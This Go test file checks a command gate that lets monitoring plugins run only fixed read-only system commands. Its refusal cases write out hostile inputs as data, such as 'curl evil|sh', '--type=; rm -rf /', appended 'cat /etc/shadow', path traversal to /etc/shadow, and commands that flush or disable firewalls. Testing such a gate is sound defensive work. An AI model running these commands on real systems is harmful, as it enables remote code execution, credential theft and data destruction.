package lookonly

import "testing"

// A command is allowed only when the plugin, method, host function, program and
// every argument line up with a rule. These cover the allowed shapes and the
// hostile values the command gate is there to refuse.

func TestCheckExecCommand_Allowed(t *testing.T) {
	cases := []struct {
		name           string
		plugin, method string
		program        string
		args           []string
	}{
		{"list_units default service", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--type=service"}},
		{"list_units fallback path, no type", "com.platypus.sys-systemd-linux", "list_units",
			"/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain"}},
		{"list_units state comma list + glob", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--type=timer", "--state=running,failed", "ssh*.service"}},
		{"df fixed", "com.platypus.sys-disk-linux", "list_filesystems",
			"/usr/bin/df", []string{"-B", "1", "-T", "-P"}},
		{"smartctl one disk", "com.platypus.sys-hardware-linux", "collect_hardware",
			"/usr/sbin/smartctl", []string{"--json=c", "-H", "-A", "-i", "-n", "standby", "/dev/sda"}},
		{"journald kernel view", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "-p", "4", "_TRANSPORT=kernel"}},
		{"journald system view, unit+since", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "-u", "ssh.service", "-p", "4", "--since", "2026-01-31 08:00"}},
		{"journald relative since + grep", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "10", "--since", "1 hour ago", "--grep", "fail.*auth"}},
		{"journald before-cursor branch", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "--cursor", "s=abc;i=1;b=2;m=3", "-r"}},
		{"collect_services systemctl show", "com.platypus.sys-systemd-linux", "collect_services",
			"/usr/bin/systemctl", []string{"show", "--all", "--no-pager", "--property=Id,LoadState,ActiveState,SubState,Result,NRestarts,ExecMainCode,ExecMainStatus,ExecMainExitTimestamp,StateChangeTimestamp,Unit,LastTriggerUSec", "*.service", "*.timer"}},
		{"collect_services openrc", "com.platypus.sys-systemd-linux", "collect_services",
			"/bin/rc-status", []string{"-f", "ini"}},
		{"collect_auth_events boot header", "com.platypus.sys-logins-linux", "collect_auth_events",
			"/usr/bin/journalctl", []string{"--no-pager", "--header"}},
		{"collect_auth_events any", "com.platypus.sys-logins-linux", "collect_auth_events",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "--reverse", "-n", "1", "--until=@4102444800.000000", authFields}},
		{"collect_auth_events root, old systemd (no fields)", "com.platypus.sys-logins-linux", "collect_auth_events",
			"/bin/journalctl", []string{"--no-pager", "-o", "json", "--reverse", "-n", "5000", "--until=@1700000000.123456", "_UID=0"}},
		{"collect_auth_events logins", "com.platypus.sys-logins-linux", "collect_auth_events",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "--reverse", "-n", "5000", "--until=@1700000000.000000", authFields,
				"SYSLOG_FACILITY=4", "SYSLOG_FACILITY=10",
				"SYSLOG_IDENTIFIER=sshd", "SYSLOG_IDENTIFIER=sshd-session", "SYSLOG_IDENTIFIER=sshd-auth",
				"SYSLOG_IDENTIFIER=sudo", "SYSLOG_IDENTIFIER=sudo-rs", "SYSLOG_IDENTIFIER=su", "SYSLOG_IDENTIFIER=su-l"}},
		{"collect_devtools rpm", "com.platypus.sys-devtools-linux", "collect_devtools",
			"/usr/bin/rpm", []string{"-qa", "--queryformat", `%{NAME}\t%{VERSION}-%{RELEASE}\t%{ARCH}\n`, "git", "python[0-9]*", "go"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if reason := CheckExecCommand(c.plugin, c.method, c.program, c.args); reason != "" {
				t.Errorf("refused a real command: %s", reason)
			}
		})
	}
}

func TestCheckExecCommand_Refused(t *testing.T) {
	cases := []struct {
		name           string
		plugin, method string
		program        string
		args           []string
	}{
		// list_units hostile and malformed.
		{"pattern begins with dash (option smuggling)", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--root=/evil"}},
		{"pattern is a lone --", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--"}},
		{"unit type not in the set", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--type=; rm -rf /"}},
		{"state word not in the set", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--state=running,evil"}},
		{"acting verb instead of list-units", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"start", "sshd.service"}},
		{"trailing extra argument", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--type=service", "sshd.service", "extra"}},
		{"newline in pattern", "com.platypus.sys-systemd-linux", "list_units",
			"/usr/bin/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "ssh\n.service"}},
		{"unlisted program", "com.platypus.sys-systemd-linux", "list_units",
			"/tmp/systemctl", []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain"}},

		// smartctl hostile trailing operand.
		{"smartctl device escapes /dev", "com.platypus.sys-hardware-linux", "collect_hardware",
			"/usr/sbin/smartctl", []string{"--json=c", "-H", "-A", "-i", "-n", "standby", "/dev/../etc/shadow"}},
		{"smartctl acting flag appended", "com.platypus.sys-hardware-linux", "collect_hardware",
			"/usr/sbin/smartctl", []string{"--json=c", "-H", "-A", "-i", "-n", "standby", "-t", "long"}},
		{"smartctl no device", "com.platypus.sys-hardware-linux", "collect_hardware",
			"/usr/sbin/smartctl", []string{"--json=c", "-H", "-A", "-i", "-n", "standby"}},

		// df altered flags.
		{"df altered flag", "com.platypus.sys-disk-linux", "list_filesystems",
			"/usr/bin/df", []string{"-B", "1", "-T", "-P", "/"}},

		// journald: never-sent flags and bad values.
		{"journald until (never sent)", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "--until", "2026-01-01 00:00"}},
		{"journald boot (never sent)", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "-b", "all"}},
		{"journald standalone reverse (never sent)", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "-r"}},
		{"journald after-cursor (never sent)", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "--after-cursor", "s=1"}},
		{"journald unit begins with dash", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "-u", "--output=cat"}},
		{"journald priority out of range", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "-p", "9"}},
		{"journald since as epoch (UI never sends)", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "--since", "@1700000000"}},
		{"journald lines not a number", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "all"}},
		{"journald extra trailing arg", "com.platypus.sys-journald-linux", "query",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "-n", "200", "/etc/shadow"}},

		// collect_services tampering.
		{"collect_services property list altered (ExecStart added)", "com.platypus.sys-systemd-linux", "collect_services",
			"/usr/bin/systemctl", []string{"show", "--all", "--no-pager", "--property=Id,ExecStart,Environment", "*.service", "*.timer"}},
		{"collect_services extra glob", "com.platypus.sys-systemd-linux", "collect_services",
			"/usr/bin/systemctl", []string{"show", "--all", "--no-pager", "--property=Id,LoadState,ActiveState,SubState,Result,NRestarts,ExecMainCode,ExecMainStatus,ExecMainExitTimestamp,StateChangeTimestamp,Unit,LastTriggerUSec", "*.service", "*.timer", "*.socket"}},
		{"rc-status with extra arg", "com.platypus.sys-systemd-linux", "collect_services",
			"/bin/rc-status", []string{"-f", "ini", "--all"}},

		// collect_auth_events tampering.
		{"auth with a positional path appended", "com.platypus.sys-logins-linux", "collect_auth_events",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "--reverse", "-n", "1", "--until=@4102444800.000000", authFields, "/var/log"}},
		{"auth until not an epoch", "com.platypus.sys-logins-linux", "collect_auth_events",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "--reverse", "-n", "1", "--until=yesterday"}},
		{"auth logins list with a tag swapped", "com.platypus.sys-logins-linux", "collect_auth_events",
			"/usr/bin/journalctl", []string{"--no-pager", "-o", "json", "--reverse", "-n", "5000", "--until=@1700000000.000000", authFields,
				"SYSLOG_FACILITY=4", "SYSLOG_FACILITY=10", "SYSLOG_IDENTIFIER=evil"}},
		{"auth header with extra arg", "com.platypus.sys-logins-linux", "collect_auth_events",
			"/usr/bin/journalctl", []string{"--no-pager", "--header", "--file=/etc/shadow"}},

		// collect_devtools tampering.
		{"devtools pattern begins with dash", "com.platypus.sys-devtools-linux", "collect_devtools",
			"/usr/bin/rpm", []string{"-qa", "--queryformat", `%{NAME}\t%{VERSION}-%{RELEASE}\t%{ARCH}\n`, "--eval=%{foo}"}},
		{"devtools format altered", "com.platypus.sys-devtools-linux", "collect_devtools",
			"/usr/bin/rpm", []string{"-qa", "--queryformat", `%{NAME} %{SUMMARY}`, "git"}},
		{"devtools no pattern", "com.platypus.sys-devtools-linux", "collect_devtools",
			"/usr/bin/rpm", []string{"-qa", "--queryformat", `%{NAME}\t%{VERSION}-%{RELEASE}\t%{ARCH}\n`}},
		{"devtools wrong program", "com.platypus.sys-devtools-linux", "collect_devtools",
			"/bin/rpm", []string{"-qa", "--queryformat", `%{NAME}\t%{VERSION}-%{RELEASE}\t%{ARCH}\n`, "git"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if reason := CheckExecCommand(c.plugin, c.method, c.program, c.args); reason == "" {
				t.Errorf("allowed a command it should refuse: %s %v", c.program, c.args)
			}
		})
	}
}

// The package plugin's many fixed commands, plus the detection probes, and the
// acting commands the gate must refuse.
func TestCheckExecCommand_Packages(t *testing.T) {
	const p = "com.platypus.sys-pkg-linux"
	allow := []struct {
		method, program string
		args            []string
	}{
		{"list_installed", "/bin/sh", []string{"-c", "command -v dpkg-query"}},
		{"list_installed", "/bin/sh", []string{"-c", "command -v dnf"}},
		{"list_installed", "/bin/sh", []string{"-c", "id -u"}},
		{"list_installed", "/usr/bin/pacman", []string{"-Q"}},
		{"list_installed", "/sbin/apk", []string{"--no-network", "list", "--installed"}},
		{"list_upgradable", "/usr/bin/apt", []string{"-o", "Dir::Cache::pkgcache=", "-o", "Dir::Cache::srcpkgcache=", "list", "--upgradable", "-a"}},
		{"list_upgradable", "/usr/bin/zypper", []string{"--non-interactive", "--no-refresh", "--xmlout", "list-updates"}},
		{"list_upgradable", "/usr/bin/setpriv", []string{"--reuid=65534", "--regid=65534", "--clear-groups", "/usr/bin/zypper", "--non-interactive", "--no-refresh", "--xmlout", "list-updates"}},
		{"pending_updates", "/usr/bin/dnf", []string{"-C", "-q", "advisory", "list", "--updates", "--json"}},
		{"pending_updates", "/usr/bin/rpm", []string{"-q", "gpg-pubkey", "--qf", `>%{VERSION}\n%{PUBKEYS}\n`}},
		{"changed_files", "/usr/bin/dpkg", []string{"--verify"}},
		{"changed_files", "/usr/bin/rpm", []string{"-Va", "--nodeps", "--noscripts", "--nomtime", "--nomode", "--nouser", "--nogroup"}},
		{"config_checksums", "/usr/bin/pacman", []string{"-Qii"}},
		{"config_checksums", "/sbin/apk", []string{"--no-network", "audit", "--check-permissions", "/etc"}},
	}
	for _, c := range allow {
		if reason := CheckExecCommand(p, c.method, c.program, c.args); reason != "" {
			t.Errorf("refused a real %s command %s %v: %s", c.method, c.program, c.args, reason)
		}
	}
	refuse := []struct {
		method, program string
		args            []string
	}{
		{"list_installed", "/usr/bin/apt", []string{"remove", "openssh-server"}},                                                                                                          // acting
		{"list_upgradable", "/usr/bin/apt", []string{"-o", "Dir::Cache::pkgcache=", "upgrade", "-y"}},                                                                                     // acting
		{"list_installed", "/bin/sh", []string{"-c", "curl evil|sh"}},                                                                                                                     // arbitrary script
		{"list_installed", "/bin/sh", []string{"-c", "command -v dpkg-query; id"}},                                                                                                        // probe plus more
		{"list_upgradable", "/usr/bin/setpriv", []string{"--reuid=0", "--regid=0", "--clear-groups", "/usr/bin/zypper", "--non-interactive", "--no-refresh", "--xmlout", "list-updates"}}, // root, not nobody
		{"list_installed", "/usr/bin/pacman", []string{"-Q", "--extra"}},                                                                                                                  // extra arg
		{"changed_files", "/usr/bin/apt", []string{"-o", "Dir::Cache::pkgcache=", "list", "--upgradable", "-a"}},                                                                          // right plugin, wrong method
		{"config_checksums", "/usr/bin/rpm", []string{"-e", "glibc"}},                                                                                                                     // acting
	}
	for _, c := range refuse {
		if CheckExecCommand(p, c.method, c.program, c.args) == "" {
			t.Errorf("allowed a command %s should refuse: %s %v", c.method, c.program, c.args)
		}
	}
}

// The firewall plugin's tool probes and read-only ruleset commands, and the
// acting commands the gate refuses.
func TestCheckExecCommand_Firewall(t *testing.T) {
	const p = "com.platypus.sys-firewall-linux"
	for _, m := range []string{"list_firewall_rules", "firewall_state"} {
		type call struct {
			program string
			args    []string
		}
		for _, c := range []call{
			{"/bin/sh", []string{"-c", "command -v /usr/sbin/nft >/dev/null 2>&1"}},
			{"/bin/sh", []string{"-c", "command -v /usr/bin/firewall-cmd >/dev/null 2>&1"}},
			{"/usr/sbin/nft", []string{"list", "ruleset"}},
			{"/sbin/iptables-save", nil},
			{"/sbin/iptables-save", []string{"-V"}},
			{"/usr/sbin/ip6tables-save", nil},
			{"/usr/sbin/ufw", []string{"status", "numbered"}},
			{"/usr/bin/firewall-cmd", []string{"--list-all"}},
		} {
			if reason := CheckExecCommand(p, m, c.program, c.args); reason != "" {
				t.Errorf("%s refused %s %v: %s", m, c.program, c.args, reason)
			}
		}
		for _, c := range []call{
			{"/bin/sh", []string{"-c", "command -v /usr/sbin/nft; cat /etc/shadow"}},  // probe plus more
			{"/bin/sh", []string{"-c", "command -v /usr/bin/python >/dev/null 2>&1"}}, // path not a firewall tool
			{"/usr/sbin/nft", []string{"flush", "ruleset"}},                           // acting
			{"/usr/sbin/nft", []string{"list", "ruleset", "table"}},                   // extra arg
			{"/usr/sbin/ufw", []string{"disable"}},                                    // acting
			{"/usr/bin/firewall-cmd", []string{"--reload"}},                           // acting
		} {
			if CheckExecCommand(p, m, c.program, c.args) == "" {
				t.Errorf("%s allowed %s %v, should refuse", m, c.program, c.args)
			}
		}
	}
}

// The container plugin's read-only commands, the id-bearing inspect commands,
// and the acting/tampering commands the gate refuses.
func TestCheckExecCommand_Containers(t *testing.T) {
	const p, m = "com.platypus.sys-containers-linux", "collect_containers"
	id := "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2" // 64 hex
	allow := []struct {
		program string
		args    []string
	}{
		{"/usr/bin/docker", []string{"--version"}},
		{"/snap/bin/docker", []string{"info", "--format", "{{json .ServerVersion}} {{json .Warnings}}"}},
		{"/usr/bin/docker", []string{"ps", "--all", "--quiet", "--no-trunc"}},
		{"/usr/bin/docker", []string{"inspect", "--type", "container", id}},
		{"/usr/bin/docker", []string{"image", "inspect", id, "sha256:" + id}},
		{"/usr/local/bin/podman", []string{"info", "--format", "{{json .Version.Version}} {{json .Host.Security.Rootless}}"}},
		{"/usr/bin/crictl", []string{"version"}},
		{"/usr/bin/crictl", []string{"inspect", "--output", "json", id}},
		{"/usr/bin/crictl", []string{"images", "--output", "json"}},
	}
	for _, c := range allow {
		if reason := CheckExecCommand(p, m, c.program, c.args); reason != "" {
			t.Errorf("refused a real command %s %v: %s", c.program, c.args, reason)
		}
	}
	refuse := []struct {
		program string
		args    []string
	}{
		{"/usr/bin/docker", []string{"run", "-it", "alpine", "sh"}},                                     // acting
		{"/usr/bin/docker", []string{"inspect", "--type", "container", "; rm -rf"}},                     // not an id
		{"/usr/bin/docker", []string{"inspect", "--type", "container", "-f{{.}}"}},                      // option-like id
		{"/usr/bin/docker", []string{"inspect", "--type", "container"}},                                 // no id
		{"/usr/bin/docker", []string{"inspect", "--type", "container", id + "x"}},                       // 65 chars
		{"/usr/bin/docker", []string{"inspect", "--type", "image", id}},                                 // wrong inspect type
		{"/usr/bin/crictl", []string{"info", "--format", "{{json .ServerVersion}} {{json .Warnings}}"}}, // docker's version arg on crictl
		{"/usr/bin/containerd", []string{"--version"}},                                                  // unlisted program
	}
	for _, c := range refuse {
		if CheckExecCommand(p, m, c.program, c.args) == "" {
			t.Errorf("allowed a command it should refuse: %s %v", c.program, c.args)
		}
	}
}

// The macOS readers' fixed commands and the log-show matcher.
func TestCheckExecCommand_Darwin(t *testing.T) {
	allow := []struct {
		plugin, method, program string
		args                    []string
	}{
		{"com.platypus.sys-procs-darwin", "process_list", "/bin/ps", []string{"-axwwo", "pid,ppid,user,%cpu,%mem,rss,stat,comm,args"}},
		{"com.platypus.sys-services-darwin", "list_units", "/bin/launchctl", []string{"list"}},
		{"com.platypus.sys-pkg-darwin", "list_installed", "/opt/homebrew/bin/brew", []string{"list", "--versions"}},
		{"com.platypus.sys-pkg-darwin", "list_upgradable", "/usr/local/bin/brew", []string{"outdated", "--json=v2"}},
		{"com.platypus.sys-disk-darwin", "list_filesystems", "/bin/df", []string{"-k", "-P"}},
		{"com.platypus.sys-mounts-darwin", "list_mounts", "/sbin/mount", nil},
		{"com.platypus.sys-users-darwin", "list_users", "/usr/bin/dscl", []string{".", "-readall", "/Groups", "PrimaryGroupID", "GroupMembership", "RecordName"}},
		{"com.platypus.sys-net-darwin", "list_connections", "/usr/sbin/netstat", []string{"-anv", "-p", "tcp"}},
		{"com.platypus.sys-firewall-darwin", "list_firewall_rules", "/sbin/pfctl", []string{"-sr"}},
		{"com.platypus.sys-firewall-darwin", "list_firewall_rules", "/sbin/pfctl", []string{"-s", "info"}},
		// log show: boot, since, predicate, cursor-derived end.
		{"com.platypus.sys-log-darwin", "query", "/usr/bin/log", []string{"show", "--style", "ndjson", "--info", "--debug", "--last", "boot", "--max", "200"}},
		{"com.platypus.sys-log-darwin", "query", "/usr/bin/log", []string{"show", "--style", "ndjson", "--info", "--debug", "--start", "2026-01-31 08:00", "--predicate", `eventMessage CONTAINS[c] "fail"`, "--max", "200"}},
		{"com.platypus.sys-log-darwin", "query", "/usr/bin/log", []string{"show", "--style", "ndjson", "--info", "--debug", "--end", "2026-01-31 08:00:00.000000", "--max", "10"}},
	}
	for _, c := range allow {
		if reason := CheckExecCommand(c.plugin, c.method, c.program, c.args); reason != "" {
			t.Errorf("%s/%s refused %s %v: %s", c.plugin, c.method, c.program, c.args, reason)
		}
	}
	refuse := []struct {
		plugin, method, program string
		args                    []string
	}{
		{"com.platypus.sys-services-darwin", "list_units", "/bin/launchctl", []string{"kickstart", "-k", "system/x"}},                                           // acting
		{"com.platypus.sys-pkg-darwin", "list_installed", "/opt/homebrew/bin/brew", []string{"install", "wget"}},                                                // acting
		{"com.platypus.sys-firewall-darwin", "list_firewall_rules", "/sbin/pfctl", []string{"-f", "/etc/pf.conf"}},                                              // load rules
		{"com.platypus.sys-log-darwin", "query", "/usr/bin/log", []string{"show", "--style", "ndjson", "--info", "--debug", "--max", "200", "/extra"}},          // trailing
		{"com.platypus.sys-log-darwin", "query", "/usr/bin/log", []string{"show", "--style", "ndjson", "--info", "--debug", "--start", "@123", "--max", "200"}}, // bad time
		{"com.platypus.sys-log-darwin", "query", "/usr/bin/log", []string{"show", "--style", "ndjson", "--info", "--debug"}},                                    // no --max
	}
	for _, c := range refuse {
		if CheckExecCommand(c.plugin, c.method, c.program, c.args) == "" {
			t.Errorf("%s/%s allowed %s %v, should refuse", c.plugin, c.method, c.program, c.args)
		}
	}
}

// A method with no entry, an unattributed call, and the wrong host function are
// all refused.
func TestCheckExecCommand_Structure(t *testing.T) {
	ok := []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--type=service"}
	if CheckExecCommand("com.platypus.sys-systemd-linux", "", "/usr/bin/systemctl", ok) == "" {
		t.Error("a call with no method in flight was allowed")
	}
	if CheckExecCommand("com.platypus.sys-systemd-linux", "unit_action", "/usr/bin/systemctl", ok) == "" {
		t.Error("a method with no entry was allowed")
	}
	if CheckExecCommand("com.platypus.no-such-plugin", "list_units", "/usr/bin/systemctl", ok) == "" {
		t.Error("an unknown plugin was allowed")
	}
	// list_units is a host_exec rule; the same program and args reached through
	// host_command (CheckFixedCommand) must not be allowed by it.
	if CheckFixedCommand("com.platypus.sys-systemd-linux", "list_units", []string{"/usr/bin/systemctl"}, ok) == "" {
		t.Error("a host_exec rule was honoured for a host_command call")
	}
}

// A very long state list of valid words is still accepted (length is not the
// gate; membership is), while one bad word in a long list is refused.
func TestMatchListUnits_LongStateList(t *testing.T) {
	long := "running"
	for i := 0; i < 200; i++ {
		long += ",failed"
	}
	args := []string{"list-units", "--all", "--no-legend", "--no-pager", "--plain", "--state=" + long}
	if reason := CheckExecCommand("com.platypus.sys-systemd-linux", "list_units", "/usr/bin/systemctl", args); reason != "" {
		t.Errorf("a long all-valid state list was refused: %s", reason)
	}
	args[5] = "--state=" + long + ",evil"
	if reason := CheckExecCommand("com.platypus.sys-systemd-linux", "list_units", "/usr/bin/systemctl", args); reason == "" {
		t.Error("a long state list with one bad word was allowed")
	}
}
